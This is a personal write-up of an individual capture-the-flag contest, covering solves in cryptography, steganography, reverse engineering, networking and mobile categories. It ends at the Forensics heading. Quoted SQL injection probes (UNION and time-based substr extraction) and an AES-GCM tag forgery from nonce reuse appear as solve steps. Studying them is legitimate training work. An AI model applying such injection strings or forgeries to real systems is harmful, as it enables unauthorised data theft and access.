# ASEAN StarQuest CTF 2026 — My Writeup



Solves, proof of concepts, dead ends, and lessons learned.

Raphael Dale R. Ogbac · b0urbonn · raphaeldale.o

19 December 2026 · 10:00 AM–5:00 PM PHT


# Contents


Background

Introduction

Chapter 1 — Warm-up Challenges (December 13)

Chapter 2 — Cryptography

Chapter 3 — Steganography

Chapter 4 — Reverse Engineering

Chapter 5 — Networking

Chapter 6 — Mobile Security

Chapter 7 — Forensics

Chapter 8 — Web Exploitation

Chapter 9 — The Chemistry Teacher (OSINT)

Chapter 10 — Danny's Secret

Loose Ends

Chapter 11 — Experience

Chapter 12 — Lessons Learned

Appendix A — Flag Index

Appendix B — Warm-up Flags

Appendix C — Photos, Screenshots and Charts

Closing


## Results


* Chimera Gate — I pulled the flag out of the file, but I don't have proof I actually submitted it. Web ended 9/10; Danny's Secret was the one left standing, and two web solves I honestly can't retrace step by step anymore (Chapter 10).

This writeup follows my day in order. I kept the exact proof of concept for each solve. Where I don't remember a step, I say so.


# Background


ASEAN StarQuest CTF 2026 is an online capture-the-flag competition run by the ASEAN-Japan Cybersecurity Capacity Building Centre (AJCCBC). It happened on Saturday, 19 December 2026. The schedule was written in Bangkok time (GMT+7), which meant doing a little mental math from Marinduque: the opening session ran 8:45–9:00 AM Bangkok time, so 9:45–10:00 AM for me. The competition itself was 9:00 AM–4:00 PM Bangkok time — that's 10:00 AM to 5:00 PM Philippine time, seven straight hours. Then a closing session, 4:00–4:30 PM Bangkok time. Opening and closing were livestreamed on the AJCCBC Facebook page.

Format-wise, it's individual and Jeopardy-style: a board of challenges grouped by category, each worth points, solve what you can in whatever order you want. No team to hide behind — your account, your submissions, your problem at hour six. (Ask me how I know.)

The fine print, in normal words:

Open to citizens of ASEAN member states, 27 years old or under — born on or after 1 January 2000.

The top five finishers each get a US$500 Hack The Box Academy voucher, after eligibility verification. Winners had to show an ID card or passport to staff right after the competition — directly to staff, not in the livestream or public chat.

Fair play: no asking another person to solve for you, no sharing accounts, no sharing flags or solutions during the competition, no attacking or disrupting the platform, no exploiting a scoring bug for advantage.

Only the provided challenges and targets were in scope. Anything outside that: stop, and report it.

Technical problems went to the #tech-support channel on the competition Discord.

The rules also said AI tools were permitted — I used tools like that to speed up research and scripting, but the calls, the checking, and every submission were mine.

One line from the rules stuck with me, honestly: StarQuest is meant as a capacity-building opportunity, not just a race for prizes. Learn something, compete fairly, monitored or not. Nobody was proctoring us individually — there were too many players for that — so the whole thing ran on honesty. I liked that. It also meant when I say later in this book "no hints," that was my own rule, not theirs. I just wanted to know what I could actually do.

So: seven hours, one laptop, a scoreboard full of people across ASEAN, and me in Marinduque with coffee going cold.


# Introduction


I am Dale — Raphael Dale R. Ogbac, an educator at Marinduque State University, founder and team lead of Pixel6, and, on 19 December 2026, player raphaeldale.o in the ASEAN StarQuest CTF. The competition ran from 10:00 AM to 5:00 PM Philippine time. My rule for myself was simple, and I said it out loud more than once that day: no hints, ever — or at least tell me if one is used. None were.

By about 11:18 AM I was at 17 of 24 challenges, with the scoreboard top at 4,500. Cryptography, reverse engineering, networking, and mobile security were already clean sweeps. Steganography and forensics were nearly there. Web exploitation was my weak spot — I admitted it myself: “d ako maalam” — and that honesty shaped the afternoon. I solved web challenges from my own terminal sessions, leaned on careful recon, and kept moving category to category instead of marrying one stuck challenge.

That breadth ended up being the whole story of my day. Jeopardy CTFs reward the player who can walk away from a stuck problem and go take the next flag instead of sulking. I parked things, came back, got fooled by decoys (more than once, lmao), and in the last hour I was still chasing Danny's Secret while the clock ate whatever margin I had left. The dead ends are in here too. Honestly, they're where I learned the most.

My setup was nothing fancy: my Mac, a terminal with too many tabs, notes scattered everywhere, and screenshots whenever something finally worked. That's basically how this whole book got written later — me going back through my own mess and going, oh right, that's how that one fell.


# Chapter 1 — Warm-up Challenges (December 13)


Six days before competition day, I worked a pre-competition set and came away with eleven flags. I did not know it yet, but those eleven taught me almost every trick the main event would reuse: trailer data after an image's logical end, covert channels in numeric packet fields, deleted files that were not really gone, and decoys by the thousand.

Bylnk IoT App set the tone. I unzipped the APK and scanned every file for flag-shaped strings in ASCII, UTF-16LE, and base64. Plain strings would have missed it: the only hit was UTF-16 text inside AndroidManifest.xml . I kept the scanner I wrote for it, because it found one real hit and zero false hits on a control APK. Russian Doll hid a ZIP after a JPEG's end-of-image marker, with the password Armstrong sitting in the JPEG comment — and 77,779 decoy files inside, exactly one of them real. Filtering by size and content, not opening files by hand, was the whole game.

The packet challenges taught me to read other people's homework. In The_Key_is_in_the_Air and later Silent Wire , a provided TLS keylog turned “decryption” into a settings change. In The_Artifact , thousands of 404s hid one successful GET /secret_flag.jpg . In N3: Silent signals , 35 DNS answer TTLs each held one ASCII character. And in Data Breach , 3,705 time-based blind SQL injection POSTs contained only 38 delayed responses — the outliers were the signal, and sorting by response time rebuilt the flag.

Forensics rounded it out: a deleted kernel_dump.bak with a base64 token in Strings Attached ; steghide with an empty password in String Theory ; a carved secret.zip whose zeroed PK header I simply repaired in Where is Phil . Deleted is not gone. A zeroed header is a repair job, not a dead end.

Lesson I carried into December 19: check the cheap stuff first — comments, metadata, appended data, empty passwords — and expect the real loot to be corroborated by a second source.

All eleven warm-up flags are listed in Appendix B. One warm-up challenge, Broken_Header, never fell; I return to it in Chapter 10.

Lesson learned Warm-ups aren't warm-ups. December 13 basically spoiled the main event for me — same tricks, bigger stage. Next time I get a practice set, I'm treating it like a cheat sheet I get to write myself.


## Warm-up PoCs, one by one



## Bylnk IoT App



### PoC — Bylnk IoT App


Take blynk-2-27-34.apk and scan every file inside it for flag-shaped strings in ASCII, UTF-16LE, UTF-16BE and base64. Plain strings / grep 'flag{' is not enough, because Android manifests and resource string pools are UTF-16.

Run the scanner I kept from this challenge. It also checks the zip comment and base64 blobs that decode to a flag.

Read the single hit: UTF-16 text inside AndroidManifest.xml. It was the only flag in the APK, and the same scanner gave zero false hits on a control APK.

Commands / payload / code:

python3 apk-flag-hunt.py blynk-2-27-34.apk

# 1 hit: AndroidManifest.xml (utf-16-le)

Result / flag:

flag{drp32k77.todoinfonet.com}


## The_Key_is_in_the_Air



### PoC — The_Key_is_in_the_Air


List the handout files before touching the capture. The TLS 1.3 capture came with an SSLKEYLOGFILE, so no cryptanalysis was needed.

Load the keylog into Wireshark/tshark with the tls.keylog_file preference and reopen the capture. The TLS sessions decrypt in place.

Follow the decrypted stream and read the plaintext flag.

Commands / payload / code:

tshark -r capture.pcap -o tls.keylog_file:<keylog-file>

# then follow the decrypted TLS stream

Result / flag:

flag{SSL_Traf1c_D3crypt3d_Succ3ss}


## Russian Doll



### PoC — Russian Doll


Check for data appended after the JPEG end-of-image marker (FF D9). A full ZIP was glued on after it.

Read the JPEG comment segment first. It contained the ZIP password: Armstrong.

Carve the ZIP from its PK signature and extract it with that password.

Do not open files by hand: there were 77,779 decoy files and exactly 1 real file. Filter by size and content until the real one is left.

Commands / payload / code:

unzip -P Armstrong carved.zip

# then filter the 77,779 decoys by size/content

Result / flag:

flag{You_Cracked_The_Pin_Armstrong}


## Green vs Red



### PoC — Green vs Red


Open the Ishihara-style PNG and do channel arithmetic instead of staring at it.

Isolate the green-dominant pixels: pixels where the green channel is clearly above red and blue.

Render only those pixels on a blank canvas. The hidden text appears.

Commands / payload / code:

from PIL import Image

im = Image.open('challenge.png').convert('RGB')

mask = Image.new('L', im.size, 0)

for x in range(im.width):

for y in range(im.height):

r, g, b = im.getpixel((x, y))

if g > r and g > b:      # green-dominant only

mask.putpixel((x, y), 255)

mask.save('green_only.png')

Result / flag:

The rendered text is flag{RGB_1s_Not_Enough}.


## The_Artifact



### PoC — The_Artifact


Open extraction.pcapng. It is full of 404 junk, so filter by status code before reading payloads.

Filtering to successful HTTP responses leaves a single hit: GET /secret_flag.jpg.

Export that HTTP object and read the flag from it.

Commands / payload / code:

tshark -r extraction.pcapng -Y "http.response.code == 200"

# sole success: GET /secret_flag.jpg  -> export object

Result / flag:

flag{n3tw0rk_f0r3ns1cs_v3ry_n0isy}


## Strings Attached



### PoC — Strings Attached


Carve deleted files from the disk image chall_1_needle.img. Deleted is not gone.

Grep the carved files for tokens and base64 blobs. A deleted kernel_dump.bak contained a base64 AuthToken.

Base64-decode the token.

Commands / payload / code:

grep -a -i "AuthToken" kernel_dump.bak

echo '<base64-token>' | base64 -d

Result / flag:

flag{Jimmy_Is_Really_Bad_At_OpSec}


## String Theory



### PoC — String Theory


Run the cheap checks on challenge.jpg first: strings, metadata, LSB, DCT. They found nothing, which pointed at a steghide payload in the DCT coefficients.

Try steghide with an empty password before brute-forcing anything.

Read the extracted secret_flag.txt (28 bytes).

Commands / payload / code:

steghide extract -sf challenge.jpg -p ""

cat secret_flag.txt

Result / flag:

flag{strings_l0v3_TGHJHG78}


## Where is Phil



### PoC — Where is Phil


Carve deleted files from chall_2.img. A deleted secret.zip came out, but its PK header had been zeroed, so unzip refused it.

Restore the ZIP local-file signature PK\x03\x04 over the zeroed first four bytes.

Open the repaired archive with the password password and read the flag inside.

Commands / payload / code:

python3 -c "d=bytearray(open('secret.zip','rb').read());\

d[0:4]=b'PK\\x03\\x04'; open('secret_fixed.zip','wb').write(d)"

unzip -P password secret_fixed.zip

Result / flag:

flag{H3ader_1s_D3str0y3d}


## SQLInjection_suggestion



### PoC — SQLInjection_suggestion


Open SQLInjection.pcap. This one is reading the attacker's homework: the capture records someone else's SQL injection.

Extract the HTTP request query strings. The requests are UNION SELECT substr(flag,...) probes exfiltrating the flag a few characters at a time.

Collect the substr pieces in order and stitch them back together.

Commands / payload / code:

tshark -r SQLInjection.pcap -Y http.request \

-T fields -e http.request.uri | grep -i substr

# reassemble the substr(flag,...) pieces in order

Result / flag:

CSG_FLAG{did_you_use_scapy?}


## N3: Silent signals



### PoC — N3: Silent signals


Unzip N3.zip to get dns.pcap and look at the numeric DNS fields, not just the names.

Read the TTL of each of the 35 DNS answers in packet order. Each TTL holds one ASCII character.

Convert the TTL values to characters.

Commands / payload / code:

tshark -r dns.pcap -Y "dns.flags.response == 1" \

-T fields -e dns.resp.ttl

# 35 TTLs -> ''.join(chr(ttl) for ttl in ttls)

Result / flag:

CSG_FLAG{Y0u_N33d_T0_Parse_DNS_TTL}


## Data Breach



### PoC — Data Breach


Open network_DataBreach.pcap. It holds 3,705 time-based blind SQL injection POSTs to /csg/join.php, each testing one character: substr((select flag from flag),pos,1) = guess.

Reassemble each HTTP flow and measure the delay between the POST and its response. Only 38 responses were delayed; those mark the true conditions.

For each flag position, take the guess with the longest delay and convert it to a character. Sorting by response time is the whole trick: the outliers are the signal. My parser (parse.py) does exactly this and prints the flag.

Honest status: I recovered the flag, but I do not have proof I submitted it. Same loose end as Chimera Gate.

Commands / payload / code:

# per position: chr(guess with max response delay)

flag = ''.join(chr(max((r for r in results if r.pos == p),

key=lambda r: r.delay).guess)

for p in range(1, 40))

Result / flag:

CSG_FLAG{https://youtu.be/wE11GYxsE7M} (recovered; submission unconfirmed)


# Chapter 2 — Cryptography


All three cryptography flags were found by about 10:11 AM. I remember the feeling: the category everyone fears fell first, and it fell to usage mistakes, not broken primitives.


## SCADA Pulse (100)


Telemetry packets were XORed with a keystream from a linear congruential generator. XORing five known-plaintext packets cancelled the plaintext and left five consecutive LCG states. From the recurrence I solved the parameters — a = 0x5851f42d4c957f2d , c = 0x14057b7ef767814f — rolled the generator forward, and decrypted the emergency packet.

AJCCBC{lc_prng_st4t3_r3c0v3ry-7d006fe85184fdb00350647e604acd3a}


### PoC — SCADA Pulse


XOR each of the five known-plaintext telemetry packets with its ciphertext. That cancels the plaintext and leaves the raw keystream, which here is five consecutive LCG states.

Solve the recurrence state = state * a + c (mod 2^64) from those states. Differences between states eliminate c; ratios of differences give a. I recovered a = 0x5851f42d4c957f2d and c = 0x14057b7ef767814f, and verified each state rolls into the next.

Roll the generator forward to the emergency packet's position, XOR, and read it.

Commands / payload / code:

a = 0x5851f42d4c957f2d

c = 0x14057b7ef767814f

state = (state * a + c) % 2**64   # repeat to target packet

plain = bytes(x ^ k for x, k in zip(ciphertext, keystream))

Result / flag:

The emergency packet decrypts to AJCCBC{lc_prng_st4t3_r3c0v3ry-7d006fe85184fdb00350647e604acd3a}.


## Ticket Sentinel (200)


Two AES-GCM tickets shared a nonce. That single reuse leaks the GHASH authentication key H ; I recovered H = 0x5599a99531b8bc5a00d2fdfe9bdb523c , forged a valid vault_export ticket with tag ce67d86ae03ccb7e2735d6fecea77a52 , and the vault opened. In any GCM challenge, repeated nonces are the first thing I check now — it is the number-one GCM mistake in real life too.

AJCCBC{gcm_f0rb1dd3n_gh4sh_k3y-c0df528bedafd8af5cb5a6e7cb78231b}


### PoC — Ticket Sentinel


Check the AES-GCM tickets for repeated nonces first. Two tickets shared a nonce under the same key, which is the whole vulnerability.

Work the GHASH polynomial equations from the two tags under that nonce. Nonce reuse leaks the authentication key: I recovered H = 0x5599a99531b8bc5a00d2fdfe9bdb523c.

Build my own vault_export ticket, encrypt it under the reused keystream, and compute a valid tag with the recovered H: ce67d86ae03ccb7e2735d6fecea77a52.

Present the forged ticket. The vault accepts the tag and opens.

Commands / payload / code:

H = 0x5599a99531b8bc5a00d2fdfe9bdb523c   # leaked by nonce reuse

forged_tag = ce67d86ae03ccb7e2735d6fecea77a52  # for vault_export

Result / flag:

AJCCBC{gcm_f0rb1dd3n_gh4sh_k3y-c0df528bedafd8af5cb5a6e7cb78231b}


## Echo KEM (300)


The post-quantum-looking KEM was LWE with a biased secret, s = 40 + t , where t is small and ternary. I removed the bias, built a lattice embedding so t became an unusually short vector, and let LLL reduction pull it out. Then I decapsulated and decrypted. “Post-quantum” in a CTF usually means “lattice, but flawed.”

AJCCBC{lll_sh0rt_v3ct0r_lwe_brk-5a5c640312c6ee24db460c9dab89f99a}


### PoC — Echo KEM


Read the KEM parameters from public_data.json: q = 12289, n = 32, m = 40. The secret is biased, s = 40 + t, with t small and ternary.

Remove the bias: bp = (b - A * 40) mod q, so bp = A*t + e with everything small.

Build the Kannan embedding my solver used (q-rows, t-rows weighted by 2, embedding row weighted by 3) so t becomes an unusually short vector, then LLL-reduce the basis (delta 0.99).

Take the short vector whose embedding entry is plus/minus 3 and whose t-part entries are in {-1, 0, 1}, and verify the error is tiny (max |e| <= 2 in my check). That is t.

Reconstruct s = 40 + t, decapsulate the shared secret, and decrypt the flag.

Commands / payload / code:

q, n, m, bias = 12289, 32, 40, 40

bp = (b - A.dot(np.full(n, bias))) % q   # = A t + e

# embedding: q*I rows, A columns + 2*I, last row [bp | 3]

R = lll(B, delta=0.99)                   # short vector -> t

s = bias + t                             # decapsulate + decrypt

Result / flag:

AJCCBC{lll_sh0rt_v3ct0r_lwe_brk-5a5c640312c6ee24db460c9dab89f99a}

Lesson learned Nobody broke the math. Every single one of these fell because someone used good crypto badly — reused a nonce, trusted a predictable generator, biased a secret. In real life it's the same. Check the usage before you fear the algorithm.


# Chapter 3 — Steganography



## Covert Pixel Dispatcher (200)


Plain LSB extraction gave garbage, which was itself the tell: the carrier pixels were selected in a PRNG-seeded order. Read in plain order, noise; read in the dispatcher's order, the message lines up. Full disclosure, this is one where my notes are thin — I remember the trick and I have the flag, but the in-between steps are gone. I'd rather tell you that than make up a cleaner version.

AJCCBC{prng_p1x3l_m4tr1x-aa502a8afd103b526bf8d3f8a8a8f663}


### PoC — Covert Pixel Dispatcher


Honest status first: I do not have a preserved step-by-step PoC for this one. My notes keep the technique and the flag, but the seed, the exact pixel order, and the intermediate extraction steps were not saved. I am not going to invent them here.

What is recorded: plain LSB extraction in normal reading order gave garbage. That was the tell that the carrier pixels were selected/ordered by a PRNG-seeded pixel matrix.

Reading the payload bits in the dispatcher's generated order, instead of left-to-right, top-to-bottom, lined the message up and decoded to the flag.

To reproduce it from scratch you would need the challenge files to recover the PRNG seeding/ordering scheme; that part is exactly what my notes lost.

Result / flag:

AJCCBC{prng_p1x3l_m4tr1x-aa502a8afd103b526bf8d3f8a8a8f663} (flag and technique preserved; exact steps not preserved)


## Silent Resonance (300)


An “ambient” auditorium recording at 48 kHz came with a sensor telemetry log, and the log was a treasure map: near-ultrasonic energy at 18,500–20,500 Hz, bursts from +2.000s to +24.080s, switching between two carriers. Two tones above hearing is binary FSK. I spectrogrammed the 18–21 kHz band, demodulated whichever tone was stronger in each symbol window, synced on the frame preamble, and decoded the flag. The gap between human hearing and the Nyquist limit is a free covert channel.

AJCCBC{ultr4s0n1c_c0v3rt_str34m-7b946b9a3e02bc26d15e3d8e51b28257}


### PoC — Silent Resonance


Read sensor_telemetry.log before listening to anything. It points at near-ultrasonic energy at 18,500-20,500 Hz, bursts from +2.000s to +24.080s in the 48 kHz auditorium_ambient.wav, switching between two carriers. Two tones above hearing is binary FSK.

Spectrogram / FFT the 18-21 kHz band to find the two carrier frequencies and the symbol timing. (The exact carrier values are not in my notes; the band and timing above are, straight from the log.)

Demodulate: in each symbol window, whichever tone is stronger is the bit. That gives the raw bit stream.

Sync on the frame preamble and decode the framed bytes.

Commands / payload / code:

# log: band 18500-20500 Hz, bursts +2.000s..+24.080s, 48 kHz wav

# FFT the 18-21 kHz band -> two FSK carriers

# per symbol window: stronger tone = bit -> preamble sync -> bytes

Result / flag:

AJCCBC{ultr4s0n1c_c0v3rt_str34m-7b946b9a3e02bc26d15e3d8e51b28257}


## Chimera Gate (100)


badge_verification.png opened like a legit badge image. But a full ZIP was concatenated after the PNG IEND chunk. PNG decoders stop at IEND; ZIP readers parse backwards from the End of Central Directory and do not care about prepended bytes. Extracting the trailer gave exfil_report.txt with the flag. Format parsers disagreeing about where a file ends is the vulnerability — in CTFs and in real data-loss-prevention bypasses.

AJCCBC{p0lygl0t_tr41l3r-331c8cea864a8b3fd46202c4b4137a15}

Small confession: I got Chimera Gate's flag out of the file, but I can't prove I ever submitted it. It lagged behind the other two stego challenges and, well. Lesson learned about finishing the boring last step.


### PoC — Chimera Gate


Open badge_verification.png. It looks like a legit badge, but compare the file size against where the PNG logically ends: a full ZIP is concatenated after the IEND chunk.

PNG decoders stop at IEND and ignore the rest; ZIP readers parse backwards from the End of Central Directory and do not care about prepended bytes. So just unzip the image.

Read exfil_report.txt from the extracted archive. The flag is in its carved-secret section. (A weights manifest/slice in the archive was flavor.)

Honest status: I recovered the flag from the file, but I cannot prove I ever submitted it.

Commands / payload / code:

binwalk badge_verification.png

unzip badge_verification.png   # ZIP trailer after IEND

cat exfil_report.txt

Result / flag:

AJCCBC{p0lygl0t_tr41l3r-331c8cea864a8b3fd46202c4b4137a15} (recovered; submission unconfirmed)

Lesson learned If extraction gives you garbage, don't quit — garbage in the wrong order is still a message. And check what's hiding after the file supposedly ends. Files lie about where they end all the time.


# Chapter 4 — Reverse Engineering



## Bastion Sentinel (100)


The ELF wanted a key like AUTH-####-####-#### and contained no useful strings. That combination means state machine: validation was a DFA eating my key character by character. Brute-forcing 10^12 keys is fantasy; extracting the transition table is an afternoon's calm work. I walked the machine to its unique accepting key, AUTH-7731-9842-8819 , and ran the binary with it.

AJCCBC{b4st10n_st4t3_m4ch1n3-4d0fbd3cb08e31d445f5f3a8fa8ba8fb}


### PoC — Bastion Sentinel


Triage bastion_agent: it wants a key like AUTH-####-####-#### and contains no useful strings. Key format plus no strings means a state machine, not a string compare.

Reverse the validation function and extract the DFA transition table (current state + input character gives next state).

Walk the machine to the unique accepting path instead of brute-forcing 10^12 keys. The accepting key is AUTH-7731-9842-8819.

Run the binary and supply that key. It accepts and prints the payload.

Commands / payload / code:

./bastion_agent AUTH-7731-9842-8819

Result / flag:

AJCCBC{b4st10n_st4t3_m4ch1n3-4d0fbd3cb08e31d445f5f3a8fa8ba8fb}


## Spectre Core (200)


A runner ELF plus firmware.spc : 564 instructions of custom VM bytecode. I reversed the dispatch loop to map opcodes, wrote a disassembler, and read the firmware like normal code. The token checks were right there; inverting them gave SP3CTR3! . A custom VM is obfuscation with extra steps, and the twenty minutes spent on a disassembler always beats an hour of guessing inputs.

AJCCBC{sp3ctr3_vm_d1s4ss3mbl3r-239e49647dcbff55196a86bd59272d1b}


### PoC — Spectre Core


You are given spectre_runner (ELF) and firmware.spc, 564 instructions of custom VM bytecode. The instruction set lives in the runner, so reverse that first.

Map the dispatch loop: opcode by opcode, what each one does (load, compare, XOR, jump, and so on).

Write a disassembler for firmware.spc using that opcode map and read the firmware like normal code.

The token checks are right there in the disassembly. Invert the transformations: the token is SP3CTR3!. Run the VM with it.

Commands / payload / code:

# reverse dispatch loop -> opcode map -> disassemble firmware.spc

# invert token checks -> SP3CTR3!

./spectre_runner firmware.spc   # supply token: SP3CTR3!

Result / flag:

AJCCBC{sp3ctr3_vm_d1s4ss3mbl3r-239e49647dcbff55196a86bd59272d1b}


## Hyperion Aegis (300)


The stripped ELF validated a 32-character key through JIT-compiled mixed boolean-arithmetic expressions — the kind of ((x ^ y) + 2*(x & y)) soup designed to make you cry in a decompiler. Simplified symbolically, it was eight linear equations over 32-bit words with an odd determinant: invertible modulo 2^32, unique solution. The key fell out: HYP3R10N_AEGIS_J1T_MBA_SOLVER_99 .

AJCCBC{hyp3r10n_j1t_c0nstr41nts-cb7ea159e72dfa9a535bd140f02bffe6}

Obfuscation changes how code looks, not what it computes. Simplify first, solve second.


### PoC — Hyperion Aegis


Triage hyperion_sentinel: stripped 64-bit ELF, 32-character key, validation through JIT-compiled mixed boolean-arithmetic expressions.

Lift the validation logic and simplify the MBA expressions symbolically instead of reading the soup line by line. Underneath, it is 8 linear equations over 32-bit words.

Check the determinant: odd, so the system is invertible modulo 2^32 and the solution is unique. Solve it with wrapping 32-bit arithmetic, not normal integer math.

The key falls out: HYP3R10N_AEGIS_J1T_MBA_SOLVER_99. Run the binary with it.

Commands / payload / code:

./hyperion_sentinel HYP3R10N_AEGIS_J1T_MBA_SOLVER_99

Result / flag:

AJCCBC{hyp3r10n_j1t_c0nstr41nts-cb7ea159e72dfa9a535bd140f02bffe6}

Lesson learned Obfuscation only buys time. A state machine, a custom VM, MBA soup — all of it still computes something simple underneath. Simplify first, and the scary binary gets a lot less scary.


# Chapter 5 — Networking



## Beacon in the Dark (100)


In sensor_stream.pcapng , 186 small packets to UDP/9200 stood out in aggregate before I read a single payload. They carried typed chunks; the type-3 chunks held the data, unencrypted. I filtered, ordered, concatenated. The signal was never hidden cryptographically — just buried in noise.

AJCCBC{un3ncrypt3d_s3ns0r_chunk_str34m-69513bd5ab12f45abee69696c162b6e9}


### PoC — Beacon in the Dark


Open sensor_stream.pcapng and count protocols/ports before reading packets. 186 small packets to UDP/9200 stood out in aggregate.

Filter to UDP/9200 and parse the typed-chunk format in the payloads. The type-3 chunks carry the data; the rest is noise.

Order the type-3 chunks and concatenate their payloads. No encryption at all: the stream was just buried.

Commands / payload / code:

tshark -r sensor_stream.pcapng -Y "udp.port == 9200"

# keep type-3 chunks, order them, concatenate payloads

Result / flag:

AJCCBC{un3ncrypt3d_s3ns0r_chunk_str34m-69513bd5ab12f45abee69696c162b6e9}


## Echoes of Exfiltration (200)


DNS queries to telemetry.ns-edge-sync.com carried 27 base32 chunks in subdomain labels, session a7f2 . Decoded, still encrypted — 532 bytes of nope. I ruled out repeating XOR, decoy-stream keystreams, RC4/PRNG, and AES/ChaCha keys from session values. Dead ends are data too. The click: the SYN label carried token c4f9a12b , and each chunk was XORed with the first bytes of sha256("c4f9a12b:<seq>") . Concatenated plaintext was gzip, then tar, then confidential_report.txt .

PoC shape: for each chunk in sequence order — base32-decode, XOR with sha256(token + ":" + seq) , concatenate, gunzip, untar, read the report.

AJCCBC{dns_subd0m41n_c0v3rt_3xf1l-f346038e59d23622173734bc6312b5f9}


### PoC — Echoes of Exfiltration


Hunt anomalous DNS in capture.pcap: queries from 192.168.10.45 to telemetry.ns-edge-sync.com, session a7f2, with 27 base32 chunks in the subdomain labels.

Base32-decode each chunk in sequence order. Still encrypted: 532 bytes of nope. I ruled out repeating XOR, decoy-stream keystreams, RC4/PRNG, and AES/ChaCha keys from session values.

The click: the SYN label carried the key token c4f9a12b. Each chunk is XORed with the first bytes of sha256("c4f9a12b:<seq>"), so every chunk has its own keystream.

Concatenate the decrypted chunks. The plaintext is gzip, then tar, then confidential_report.txt.

Commands / payload / code:

import base64, hashlib

out = b''

for seq, label in enumerate(chunks):       # 27 chunks, in order

raw = base64.b32decode(label)

ks = hashlib.sha256(f"c4f9a12b:{seq}".encode()).digest()

out += bytes(c ^ ks[i] for i, c in enumerate(raw))

# out -> gunzip -> untar -> confidential_report.txt

Result / flag:

AJCCBC{dns_subd0m41n_c0v3rt_3xf1l-f346038e59d23622173734bc6312b5f9}


## Silent Wire (300)


TLS 1.3 everywhere, plus sslkeys.log in the handout. I loaded the keylog, decrypted, and triaged by SNI: the flow to telemetry.crowdsentinel-cloud.com speaking HTTP/2 gRPC was not browsing. Its protobuf chunks, sequence 0–3 with CRC32 checks, concatenated and zlib-decompressed — the 78 da magic gives it away — into the flag.

AJCCBC{grpc_pr0t0buf_http2_d1ss3ct-6d88331d45745e55d439f183cf09bcf7}


### PoC — Silent Wire


The handout is traffic.pcapng (TLS 1.3 everywhere) plus sslkeys.log. Load the keylog; decryption is a settings change, not cryptanalysis.

Triage the decrypted flows by SNI. The flow to telemetry.crowdsentinel-cloud.com speaking HTTP/2 gRPC is not browsing; that is the covert channel.

Dissect the gRPC stream: protobuf chunks, sequence 0-3, with CRC32 checks confirming order and integrity.

Concatenate the chunk payloads and zlib-decompress. The 78 da magic gives the format away.

Commands / payload / code:

tshark -r traffic.pcapng -o tls.keylog_file:sslkeys.log

# SNI: telemetry.crowdsentinel-cloud.com (HTTP/2 gRPC)

# protobuf chunks seq 0-3, CRC32 ok -> concat -> zlib decompress

Result / flag:

AJCCBC{grpc_pr0t0buf_http2_d1ss3ct-6d88331d45745e55d439f183cf09bcf7}

Lesson learned The key always travels with the data somehow — in a handshake, in a handout, in plain chunks buried in noise. Count and sort before you read. The boring aggregate view found things payload-reading wouldn't.


# Chapter 6 — Mobile Security



## Shadow Courier (100)


DeepLinkDropper.apk carried assets/vault.enc . The app must decrypt that vault at runtime, so everything needed is inside the APK: the dex held a hardcoded token, CYBER-MASTER-2026 , plus a salt, and SHA256(token + salt) was the AES-CBC key. I decrypted offline. No emulator, no running the app. Client-side secrets are not secret.

AJCCBC{d33p_l1nk_dr0pp3r-f7e289bcabf53dbe35d152ada6d386a6}


### PoC — Shadow Courier


Unzip DeepLinkDropper.apk and check assets/ first: assets/vault.enc is the target.

Decompile/string the dex. It holds a hardcoded token, CYBER-MASTER-2026, plus a salt, and the derivation: SHA256(token + salt) is the AES-CBC key. (The salt value itself is not in my notes; read it from the dex next to the token, same as I did.)

Decrypt vault.enc offline with that key. No emulator, no running the app: if the app can decrypt it on a phone, I can decrypt it on my laptop.

Commands / payload / code:

unzip DeepLinkDropper.apk -d apk/   # assets/vault.enc

key = SHA256("CYBER-MASTER-2026" + salt)  # salt from dex

# AES-CBC decrypt apk/assets/vault.enc with key

Result / flag:

AJCCBC{d33p_l1nk_dr0pp3r-f7e289bcabf53dbe35d152ada6d386a6}


## Rogue MDM Core (200)


The Java layer was a shell; the real check lived in libmdmcore.so , shipped for both arm64 and x86_64. I reversed the x86_64 build — same logic, friendlier instruction set — understood the JNI S-box/checksum transform, and inverted it to the accepted passcode MDM-ALPHA-SEC-26 . Moving checks to native code slows analysis; it does not stop it. And when an APK ships two ABIs, it gives the reverser a choice. Take the easy one.

AJCCBC{jn1_sbox_ch3ck5um-7e750c1d7798b48ed0d4499c9467acaf}


### PoC — Rogue MDM Core


Unzip RogueMDM.apk. The Java layer is a shell; the real check is native, in libmdmcore.so, shipped for both arm64 and x86_64.

Reverse the x86_64 build. Same logic, friendlier instruction set. Shipping two ABIs gives the reverser a choice; take the easy one.

Understand the JNI S-box/checksum transform the validation applies to the passcode, then invert it against the baked-in comparison values. (The S-box table itself is not in my notes; it is read out of the .so during this step.)

The accepted passcode is MDM-ALPHA-SEC-26. Enter/verify it to release the flag.

Commands / payload / code:

unzip RogueMDM.apk -d apk/

# reverse apk/lib/x86_64/libmdmcore.so (JNI S-box/checksum)

# invert transform -> passcode MDM-ALPHA-SEC-26

Result / flag:

AJCCBC{jn1_sbox_ch3ck5um-7e750c1d7798b48ed0d4499c9467acaf}


## Stealth DRM Guard (300)


A tiny visible dex, an encrypted assets/stage2.bin , and libdrmguard.so : a loader pattern. The intended route was probably Frida hooking at runtime; I took the static route — reversed the ChaCha20 key derivation in the native lib, decrypted stage 2 into a second dex, read LicenseManager , solved its token equations for the license key, and decrypted the license ciphertext.

AJCCBC{fr1da_unh00k_gu4rd-dede786c3f19938f9c9454ad1a8dcba8}

My APK triage order now: assets, dex strings, native libs — and the x86_64 build first.


### PoC — Stealth DRM Guard


Recognize the loader pattern in StealthDRM.apk: a tiny visible dex, an encrypted assets/stage2.bin, and libdrmguard.so. Do not analyze the loader's UI; find the key derivation.

Reverse the ChaCha20 key derivation in libdrmguard.so and decrypt stage2.bin statically. (The derived key/nonce values are not in my notes; they come out of the native lib in this step. The intended route was probably runtime hooking; static reversal got me there too.)

The decrypted stage 2 is a second dex. Read LicenseManager in it.

Solve its token equations for the license key, then decrypt the license ciphertext.

Commands / payload / code:

unzip StealthDRM.apk -d apk/   # assets/stage2.bin, libdrmguard.so

# ChaCha20-decrypt stage2.bin (key derivation from libdrmguard.so)

# read LicenseManager in stage-2 dex -> solve equations -> decrypt

Result / flag:

AJCCBC{fr1da_unh00k_gu4rd-dede786c3f19938f9c9454ad1a8dcba8}

Lesson learned If the app can decrypt it on my phone, I can decrypt it on my laptop. Client-side secrets aren't secrets, native code just slows you down, and if they ship an x86_64 build, take the gift.


# Chapter 7 — Forensics



## Sticky Fingers


